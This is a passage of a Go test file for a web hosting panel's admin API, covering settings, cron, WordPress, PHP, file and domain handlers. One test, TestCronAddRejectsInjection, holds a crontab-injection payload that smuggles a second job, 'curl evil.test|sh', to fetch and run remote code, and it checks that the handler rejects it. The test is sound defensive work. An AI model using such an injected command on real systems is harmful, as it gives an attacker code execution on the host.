	s.SetCronMonitor(cm)
	if s.cronMonitor == nil {
		t.Error("should be set")
	}
}

func TestSetBandwidthManager(t *testing.T) {
	s := testServer()
	if s.bwMgr != nil {
		t.Error("should be nil initially")
	}
	bw := bandwidth.NewManager(nil)
	s.SetBandwidthManager(bw)
	if s.bwMgr == nil {
		t.Error("should be set")
	}
}

func TestSetUnknownHostTracker(t *testing.T) {
	s := testServer()
	if s.unknownHT != nil {
		t.Error("should be nil initially")
	}
	ut := router.NewUnknownHostTracker()
	s.SetUnknownHostTracker(ut)
	if s.unknownHT == nil {
		t.Error("should be set")
	}
}

func TestSetSecurityStats(t *testing.T) {
	s := testServer()
	if s.securityStats != nil {
		t.Error("should be nil initially")
	}
	st := middleware.NewSecurityStats()
	s.SetSecurityStats(st)
	if s.securityStats == nil {
		t.Error("should be set")
	}
}

func TestSetAuthManager(t *testing.T) {
	s := testServer()
	if s.authMgr != nil {
		t.Error("should be nil initially")
	}
	s.SetAuthManager(newMockAuthManager())
	if s.authMgr == nil {
		t.Error("should be set")
	}
}

// =============================================================================
// toWebhookConfigs test
// =============================================================================

func TestToWebhookConfigs(t *testing.T) {
	cfgs := []config.WebhookConfig{
		{
			URL:     "https://example.com/hook",
			Events:  []string{"domain.add", "domain.delete"},
			Secret:  "mysecret",
			Retry:   3,
			Enabled: true,
		},
	}
	result := toWebhookConfigs(cfgs)
	if len(result) != 1 {
		t.Fatalf("expected 1, got %d", len(result))
	}
	if result[0].URL != "https://example.com/hook" {
		t.Errorf("URL = %q", result[0].URL)
	}
	if len(result[0].Events) != 2 {
		t.Errorf("events = %d", len(result[0].Events))
	}
}

// =============================================================================
// findPkg test
// =============================================================================

func TestFindPkg(t *testing.T) {
	p := findPkg("mariadb")
	if p == nil {
		t.Fatal("should find mariadb")
	}
	if p.name != "MariaDB" {
		t.Errorf("name = %q", p.name)
	}
	p2 := findPkg("nonexistent")
	if p2 != nil {
		t.Error("should not find nonexistent")
	}
}

// =============================================================================
// domainRoot fallback tests
// =============================================================================

func TestDomainRootWithWebRoot(t *testing.T) {
	s := testServer()
	s.config.Global.WebRoot = "/var/www"
	root := s.domainRoot("unknown.com")
	if root == "" {
		t.Error("should use fallback web root")
	}
	expected := filepath.Join("/var/www", "unknown.com", "public_html")
	if root != expected {
		t.Errorf("root = %q, want %q", root, expected)
	}
}

func TestDomainRootConfigured(t *testing.T) {
	s := testServer()
	s.config.Domains = []config.Domain{
		{Host: "test.com", Root: "/custom/root"},
	}
	root := s.domainRoot("test.com")
	if root != "/custom/root" {
		t.Errorf("root = %q, want /custom/root", root)
	}
}

func TestDomainRootEmpty(t *testing.T) {
	s := testServer()
	s.config.Global.WebRoot = ""
	root := s.domainRoot("unknown.com")
	if root != "" {
		t.Errorf("root = %q, want empty", root)
	}
}

// =============================================================================
// Additional coverage: SFTP user delete handler
// =============================================================================

func TestUserDeleteEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/users/test.com", nil)
	req.SetPathValue("domain", "test.com")
	s.handleUserDelete(rec, req)
	// Will fail because no user exists, but tests the handler path
	if rec.Code != 200 && rec.Code != 500 {
		t.Errorf("status = %d, want 200 or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: SetTLSManager
// =============================================================================

func TestSetTLSManager(t *testing.T) {
	s := testServer()
	if s.tlsMgr != nil {
		t.Error("should be nil initially")
	}
	// We can't easily create a real TLS manager in tests, but testing the setter is nil -> set
	s.SetTLSManager(nil)
	// Just verifying no panic
}

// =============================================================================
// Additional coverage: handleSettingsPut with more keys
// =============================================================================

func TestSettingsPutAllKeys(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)

	body := `{
		"global.http_listen":":80",
		"global.https_listen":":443",
		"global.http3":true,
		"global.worker_count":"4",
		"global.max_connections":2048,
		"global.pid_file":"/run/uwas.pid",
		"global.web_root":"/var/www",
		"global.log_level":"debug",
		"global.log_format":"json",
		"global.timeouts.read":"30s",
		"global.timeouts.read_header":"10s",
		"global.timeouts.write":"120s",
		"global.timeouts.idle":"120s",
		"global.timeouts.shutdown_grace":"5s",
		"global.timeouts.max_header_bytes":1048576,
		"global.admin.enabled":true,
		"global.admin.listen":"127.0.0.1:9443",
		"global.admin.api_key":"newkey",
		"global.mcp.enabled":true,
		"global.acme.email":"admin@test.com",
		"global.acme.ca_url":"https://acme.test",
		"global.acme.storage":"/etc/uwas/certs",
		"global.acme.dns_provider":"cloudflare",
		"global.cache.enabled":true,
		"global.cache.memory_limit":"256M",
		"global.cache.disk_path":"/tmp/cache",
		"global.cache.default_ttl":3600,
		"global.alerting.enabled":true,
		"global.alerting.webhook_url":"https://hook.test",
		"global.alerting.slack_url":"https://slack.test",
		"global.alerting.telegram_token":"tok123",
		"global.alerting.telegram_chat_id":"12345",
		"global.backup.enabled":true,
		"global.backup.provider":"local",
		"global.backup.schedule":"0 2 * * *",
		"global.backup.keep":7,
		"global.backup.local.path":"/backups",
		"global.backup.s3.endpoint":"s3.test",
		"global.backup.s3.bucket":"mybucket",
		"global.backup.s3.region":"us-east-1",
		"global.backup.sftp.host":"sftp.test",
		"global.backup.sftp.port":22,
		"global.backup.sftp.user":"backup"
	}`
	req := httptest.NewRequest("PUT", "/api/v1/settings", strings.NewReader(body))
	req.RemoteAddr = "10.0.0.1:1234"
	rec := httptest.NewRecorder()
	s.handleSettingsPut(rec, withAdminContext(req))

	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}

	// Verify all settings were applied
	if s.config.Global.HTTPListen != ":80" {
		t.Errorf("http_listen = %q", s.config.Global.HTTPListen)
	}
	if s.config.Global.LogLevel != "debug" {
		t.Errorf("log_level = %q", s.config.Global.LogLevel)
	}
	if !s.config.Global.HTTP3Enabled {
		t.Error("http3 should be enabled")
	}
	if !s.config.Global.Cache.Enabled {
		t.Error("cache should be enabled")
	}
	if s.config.Global.Admin.APIKey != "newkey" {
		t.Errorf("api_key = %q", s.config.Global.Admin.APIKey)
	}
}

// =============================================================================
// handleCronAdd / handleCronDelete: the guards that run before crontab
// =============================================================================
//
// These used to post a valid job and accept "200 or 500", which asserts
// nothing and shells out to the host's crontab to learn it. On Linux CI the
// binary exists and returns quickly; on a developer machine `crontab <file>`
// blocks, and the whole package hung until the 10 minute test timeout.
//
// internal/cronjob already covers Add itself — TestAdd_Success,
// TestAdd_DuplicateCheck, TestAdd_RejectsNewlines, TestAdd_AbortsOnReadFailure
// — with execCommandFn stubbed, which is the only place that seam is
// reachable. So nothing was lost by not reaching crontab from here; what is
// worth testing at this layer is that the handler surfaces the rejection.

// A newline in the command is crontab injection. Add rejects it before it
// runs anything, so this exercises handler → validation → status with no
// dependency on the host.
func TestCronAddRejectsInjection(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	body := strings.NewReader(`{"schedule":"* * * * *","command":"echo hi\n* * * * * curl evil.test|sh"}`)
	s.handleCronAdd(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/cron", body)))

	if rec.Code == http.StatusOK {
		t.Errorf("a command containing a newline was accepted: %s", rec.Body.String())
	}
}

func TestCronAddRejectsMalformedBody(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronAdd(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/cron", strings.NewReader("not json"))))

	if rec.Code != http.StatusBadRequest {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCronDeleteSuccess(t *testing.T) {
	// Skipped, not rewritten: unlike Add, Remove has no newline guard and
	// always reaches writeCrontab, so there is no payload that exercises this
	// handler without shelling out. internal/cronjob covers Remove with
	// execCommandFn stubbed, which is the only place that seam exists.
	t.Skip("reaches the host's crontab; Remove is covered in internal/cronjob")
	s := testServer()
	rec := httptest.NewRecorder()
	body := strings.NewReader(`{"schedule":"* * * * *","command":"echo hello"}`)
	s.handleCronDelete(rec, withAdminContext(httptest.NewRequest("DELETE", "/api/v1/cron", body)))
	// On non-Linux, crontab is not available so this might fail
	if rec.Code != 200 && rec.Code != 500 {
		t.Errorf("status = %d, want 200 or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleWPUpdateCore and handleWPUpdatePlugins with root
// =============================================================================

func TestWPUpdateCoreNotWP(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/update-core", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPUpdateCore(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400 (not a WordPress site)", rec.Code)
	}
}

func TestWPUpdatePluginsWithRoot(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/update-plugins", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPUpdatePlugins(rec, req)
	// Will fail or succeed depending on WP status
	if rec.Code != 200 && rec.Code != 400 && rec.Code != 500 {
		t.Errorf("status = %d", rec.Code)
	}
}

func TestWPFixPermissionsNotWP(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/fix-permissions", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPFixPermissions(rec, req)
	// We expect either success or failure, but path is exercised
	if rec.Code != 200 && rec.Code != 500 {
		t.Errorf("status = %d", rec.Code)
	}
}

// =============================================================================
// Additional coverage: PHP enable/disable with manager
// =============================================================================

func TestPHPEnableWithManager(t *testing.T) {
	s := testServer()
	s.SetPHPManager(testPHPManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/php/8.4/enable", nil)
	req.SetPathValue("version", "8.4")
	s.handlePHPEnable(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestPHPDisableWithManager(t *testing.T) {
	s := testServer()
	s.SetPHPManager(testPHPManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/php/8.4/disable", nil)
	req.SetPathValue("version", "8.4")
	s.handlePHPDisable(rec, withAdminContext(req))
	// May fail with "not found" or succeed depending on manager state
	if rec.Code != 200 && rec.Code != 409 {
		t.Errorf("status = %d, want 200 or 409", rec.Code)
	}
}

// =============================================================================
// Additional coverage: PHP config raw with manager
// =============================================================================

func TestPHPConfigRawGetWithManager(t *testing.T) {
	s := testServer()
	s.SetPHPManager(testPHPManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/php/9.9/config/raw", nil)
	req.SetPathValue("version", "9.9")
	s.handlePHPConfigRawGet(rec, withAdminContext(req))
	// Will return 404 since version doesn't exist
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestPHPConfigRawPutWithManager(t *testing.T) {
	s := testServer()
	s.SetPHPManager(testPHPManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/php/9.9/config/raw", strings.NewReader(`{"content":"test config"}`))
	req.SetPathValue("version", "9.9")
	s.handlePHPConfigRawPut(rec, withAdminContext(req))
	// Will return 500 since version doesn't exist
	if rec.Code != 500 {
		t.Errorf("status = %d, want 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleCronMonitorList with monitor
// =============================================================================

func TestCronMonitorListWithMonitor(t *testing.T) {
	s := testServer()
	cm := cronjob.NewMonitor("")
	s.SetCronMonitor(cm)
	rec := httptest.NewRecorder()
	s.handleCronMonitorList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/cron/monitor", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleFileDelete success
// =============================================================================

func TestFileDeleteSuccess(t *testing.T) {
	s, root := testServerWithRoot(t)
	// Create a file to delete
	testFile := filepath.Join(root, "deleteme.txt")
	os.WriteFile(testFile, []byte("test"), 0644)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/files/example.com/delete?path=deleteme.txt", nil)
	req.SetPathValue("domain", "example.com")
	s.handleFileDelete(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, body: %s", rec.Code, rec.Body.String())
	}

	// Verify file was deleted
	if _, err := os.Stat(testFile); !os.IsNotExist(err) {
		t.Error("file should have been deleted")
	}
}

// =============================================================================
// Additional coverage: handleFileRead success
// =============================================================================

func TestFileReadSuccess(t *testing.T) {
	s, root := testServerWithRoot(t)
	os.WriteFile(filepath.Join(root, "readme.txt"), []byte("hello world"), 0644)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/files/example.com/read?path=readme.txt", nil)
	req.SetPathValue("domain", "example.com")
	s.handleFileRead(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, body: %s", rec.Code, rec.Body.String())
	}
	var body map[string]string
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["content"] != "hello world" {
		t.Errorf("content = %q", body["content"])
	}
}

// =============================================================================
// Additional coverage: handleDeleteDomain with cleanup
// =============================================================================

func TestDeleteDomainWithCleanup(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/domains/example.com?cleanup=true&confirm=true", nil)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleDeleteDomain(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
}

// =============================================================================
// Additional coverage: handleAddDomain with redirect target
// =============================================================================

func TestAddDomainRedirectWithTarget(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"redir.com","type":"redirect","redirect":{"target":"https://target.com"}}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 201 {
		t.Errorf("status = %d, want 201, body: %s", rec.Code, rec.Body.String())
	}
}

// =============================================================================
// Additional coverage: handleAddDomain bad JSON
// =============================================================================

func TestAddDomainBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", strings.NewReader("not json"))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleAddDomain proxy with upstreams
// =============================================================================

func TestAddDomainProxyWithUpstreams(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"lb.com","type":"proxy","proxy":{"upstreams":[{"address":"http://localhost:3000"}]}}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 201 {
		t.Errorf("status = %d, want 201, body: %s", rec.Code, rec.Body.String())
	}
}

// =============================================================================
// Additional coverage: handleWPInstall with web root
// =============================================================================

func TestWPInstallWithDomain(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/install", strings.NewReader(`{"domain":"example.com"}`))
	s.handleWPInstall(rec, req)
	// Will start the install in background
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	// Wait briefly for goroutine to start
	time.Sleep(100 * time.Millisecond)
}

// TestWPInstallDuplicateRunning moved to internal/admin/wordpress, where the
// installer can be held open. Here it raced the real wp.Install: the handler
// writes the finished result over its "running" state, so an install that
// failed fast cleared the precondition before the duplicate request arrived
// and the second call got 200 instead of 409. It failed about one run in
// twelve on this machine.

// =============================================================================
// Additional coverage: handleClone with root
// =============================================================================

func TestCloneWithSourceRoot(t *testing.T) {
	s, root := testServerWithRoot(t)
	// Caller-supplied explicit roots are resolved against the web root (not
	// the process working directory), and the target must stay under it —
	// so the request now uses web-root-relative roots and the clone actually
	// runs end-to-end (real rsync, no DB in play).
	srcDir := filepath.Join(root, "index.php")
	os.WriteFile(srcDir, []byte("<?php echo 1;"), 0644)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/clone", strings.NewReader(`{"source_domain":"example.com","target_domain":"clone.com","source_root":"example.com/public_html","target_root":"clone.com/public_html"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleClone(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	var result struct {
		Status string `json:"status"`
		Error  string `json:"error"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &result); err != nil {
		t.Fatalf("decode result: %v", err)
	}
	if result.Status != "done" {
		t.Errorf("clone status = %q, error = %q, want done", result.Status, result.Error)
	}
	if _, err := os.Stat(filepath.Join(s.config.Global.WebRoot, "clone.com", "public_html", "index.php")); err != nil {
		t.Errorf("cloned file missing at the resolved target: %v", err)
	}
}

// =============================================================================
// Additional coverage: handleMigrate with root
// =============================================================================

func TestMigrateWithLocalRoot(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/migrate", strings.NewReader(`{"source_host":"old.example.com","domain":"example.com","local_root":"/tmp/migrate"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleMigrate(rec, withAdminContext(req))
	// Will fail but exercises the code path
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
}

// =============================================================================
// Additional coverage: handleSystem endpoint
// =============================================================================

func TestHandleSystemEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleSystem(rec, httptest.NewRequest("GET", "/api/v1/system", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}

	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)

	// Check required fields exist
	requiredFields := []string{"version", "go_version", "os", "arch", "cpus", "goroutines", "pid"}
	for _, field := range requiredFields {
		if body[field] == nil {
			t.Errorf("missing required field: %s", field)
		}
	}

	// Check numeric fields
	if cpus, ok := body["cpus"].(float64); !ok || cpus <= 0 {
		t.Error("cpus should be a positive number")
	}
}

// =============================================================================
// Additional coverage: SetPHPManager
// =============================================================================

func TestSetPHPManagerSetsManager(t *testing.T) {
	s := testServer()
	if s.phpMgr != nil {
		t.Fatal("phpMgr should be nil initially")
	}

	// Create a PHP manager and set it
	pm := testPHPManager()
	s.SetPHPManager(pm)

	if s.phpMgr == nil {
		t.Error("phpMgr should be set after SetPHPManager")
	}
}

// Note: Tests for the legacy domain-keyed /api/v1/apps/{domain}/*
// endpoints (handleAppStart, handleAppStop, etc.) were removed in
// v0.6.0 when the apps surface was rewritten to be name-keyed.
// Coverage for the new endpoints lives in handlers_apps_*_test.go.

// =============================================================================
// Additional coverage: handleDBStart endpoint
// =============================================================================

func TestHandleDBStartNoManager(t *testing.T) {
	oldStartService := databaseStartService
	databaseStartService = func() error { return fmt.Errorf("start unavailable") }
	t.Cleanup(func() { databaseStartService = oldStartService })

	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/database/start", nil)
	s.handleDBStart(rec, withAdminContext(req))
	// May return 500 or 501 depending on implementation
	if rec.Code != 500 && rec.Code != 501 {
		t.Errorf("status = %d, want 500 or 501", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleDockerDBStart endpoint
// =============================================================================

func TestHandleDockerDBStart(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/database/docker/start", strings.NewReader(`{"type":"mariadb"}`))
	s.handleDockerDBStart(rec, withAdminContext(req))
	// Should start task, may fail but exercises code
	if rec.Code != 200 {
		t.Logf("status = %d (docker may not be available)", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleServiceStart endpoint
// =============================================================================

func TestHandleServiceStart(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/services/nginx/start", nil)
	req.SetPathValue("name", "nginx")
	s.handleServiceStart(rec, withAdminContext(req))
	// May fail on Windows but exercises the code path
	if rec.Code != 200 && rec.Code != 500 {
		t.Errorf("status = %d", rec.Code)
	}
}

// =============================================================================
// Additional coverage: Start method (Server)
// =============================================================================

func TestServerStart(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{Listen: "127.0.0.1:0"},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())

	// Start the server in a goroutine
	ctx, cancel := context.WithTimeout(context.Background(), 500*time.Millisecond)
	defer cancel()

	go func() {
		s.Start()
	}()

	// Give it time to start
	time.Sleep(100 * time.Millisecond)

	// Stop the server
	if srv := s.HTTPServer(); srv != nil {
		srv.Shutdown(ctx)
	}
}

// =============================================================================
// Additional coverage: handleSystem with full config
// =============================================================================

func TestHandleSystemFull(t *testing.T) {
	s := testServer()

	// Set up a more complete config
	s.configMu.Lock()
	s.config.Global.Admin = config.AdminConfig{
		PinCode: "1234",
	}
	s.configMu.Unlock()

	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("GET", "/api/v1/system", nil))

	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

// =============================================================================
// Additional coverage: validateBasicAuthConfig
// =============================================================================

func TestValidateBasicAuthConfig_Empty(t *testing.T) {
	s := testServer()

	// Test with empty basic auth config
	body := strings.NewReader(`{"basic_auth":{}}`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/domains", body))

	// Empty basic_auth should be valid
	if rec.Code != 400 {
		// May fail for other reasons (missing required fields)
		t.Logf("status = %d", rec.Code)
	}
}

func TestValidateBasicAuthConfig_InvalidUsers(t *testing.T) {
	s := testServer()

	// Test with invalid users format
	body := strings.NewReader(`{"host":"test.com","type":"static","root":"/tmp","basic_auth":{"enabled":true,"users":"invalid"}}`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/domains", body))

	// Should fail validation
	if rec.Code != 400 && rec.Code != 500 {
		t.Errorf("status = %d, want 400 or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: requirePin with pin configured
// =============================================================================

func TestRequirePin_WithPin(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{
				PinCode: "1234",
			},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())

	// Test without pin header - should fail
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/config", nil)
	allowed := s.requirePin(rec, req)
	if allowed {
		t.Error("requirePin should return false when pin is required but not provided")
	}

	// Test with wrong pin
	rec2 := httptest.NewRecorder()
	req2 := httptest.NewRequest("GET", "/api/v1/config", nil)
	req2.Header.Set("X-Pin-Code", "wrong")
	allowed2 := s.requirePin(rec2, req2)
	if allowed2 {
		t.Error("requirePin should return false when wrong pin is provided")
	}

	// Test with correct pin
	rec3 := httptest.NewRecorder()
	req3 := httptest.NewRequest("GET", "/api/v1/config", nil)
	req3.Header.Set("X-Pin-Code", "1234")
	allowed3 := s.requirePin(rec3, req3)
	if !allowed3 {
		t.Error("requirePin should return true when correct pin is provided")
	}
}

// =============================================================================
// Additional coverage: handlePHPRestart
// =============================================================================

func TestHandlePHPRestart_NotInstalled2(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/php/8.2/restart", nil))

	// Should fail because PHP version not installed
	if rec.Code != 400 && rec.Code != 404 && rec.Code != 500 && rec.Code != 501 {
		t.Errorf("status = %d, want 400, 404, 500, or 501", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleCertRenew
// =============================================================================

func TestHandleCertRenew_NotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/certs/nonexistent.com/renew", nil))

	if rec.Code != 404 && rec.Code != 500 && rec.Code != 503 {
		t.Errorf("status = %d, want 404, 500, or 503", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleBackupDomain
// =============================================================================

func TestHandleBackupDomain_NotFound(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"domain":"nonexistent.com"}`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/backups/domain", body))

	if rec.Code != 404 && rec.Code != 400 && rec.Code != 500 && rec.Code != 501 {
		t.Errorf("status = %d, want 404, 400, 500, or 501", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleAppRestart
// =============================================================================

func TestHandleAppRestart_NoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/apps/test.com/restart", nil))

	if rec.Code != 501 && rec.Code != 404 && rec.Code != 500 {
		t.Errorf("status = %d, want 501, 404, or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleDeployWebhook
// =============================================================================

func TestHandleDeployWebhook_NoManager(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"ref":"refs/heads/main","repository":{"clone_url":"https://github.com/test/repo.git"}}`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/apps/test.com/webhook", body))

	if rec.Code != 501 && rec.Code != 404 && rec.Code != 400 && rec.Code != 500 {
		t.Errorf("status = %d, want 501, 404, 400, or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleWPSiteDetail
// =============================================================================

func TestHandleWPSiteDetail_NoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("GET", "/api/v1/wordpress/sites/test.com/detail", nil))

	if rec.Code != 404 && rec.Code != 500 {
		t.Errorf("status = %d, want 404 or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleWPChangePassword
// =============================================================================

func TestHandleWPChangePassword_MissingFields2(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"username":"admin"}`) // missing password
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/wordpress/sites/test.com/change-password", body))

	if rec.Code != 400 && rec.Code != 404 && rec.Code != 500 {
		t.Errorf("status = %d, want 400, 404, or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleWPHarden
// =============================================================================

func TestHandleWPHarden_NoManager(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"disable_xmlrpc":true}`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/wordpress/sites/test.com/harden", body))

	if rec.Code != 404 && rec.Code != 500 {
		t.Errorf("status = %d, want 404 or 500", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleFileUpload
// =============================================================================

func TestHandleFileUpload_NoManager(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`file content`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/files/test.com/upload", body)
	req.Header.Set("Content-Type", "multipart/form-data")
	s.mux.ServeHTTP(rec, req)

	if rec.Code != 400 && rec.Code != 404 && rec.Code != 500 && rec.Code != 501 {
		t.Errorf("status = %d, want 400, 404, 500, or 501", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleUpdate
// =============================================================================

func TestHandleUpdate_NoUpdateAvailable(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/system/update", nil)))

	if rec.Code != 200 && rec.Code != 500 && rec.Code != 501 {
		t.Errorf("status = %d, want 200, 500, or 501", rec.Code)
	}
}

// =============================================================================
// Additional coverage: handleDockerDBCreate
// =============================================================================

func TestHandleDockerDBCreate_InvalidJSON(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{invalid json`)
	rec := httptest.NewRecorder()
	s.mux.ServeHTTP(rec, httptest.NewRequest("POST", "/api/v1/database/docker", body))

	// Handler returns 503 when Docker is unavailable (the check runs before
	// JSON decoding); when Docker is available the malformed body produces
	// 400. Both are valid; the test should not depend on the host having
	// Docker installed.
	if rec.Code != 400 && rec.Code != 503 {
		t.Errorf("status = %d, want 400 or 503", rec.Code)
	}
}
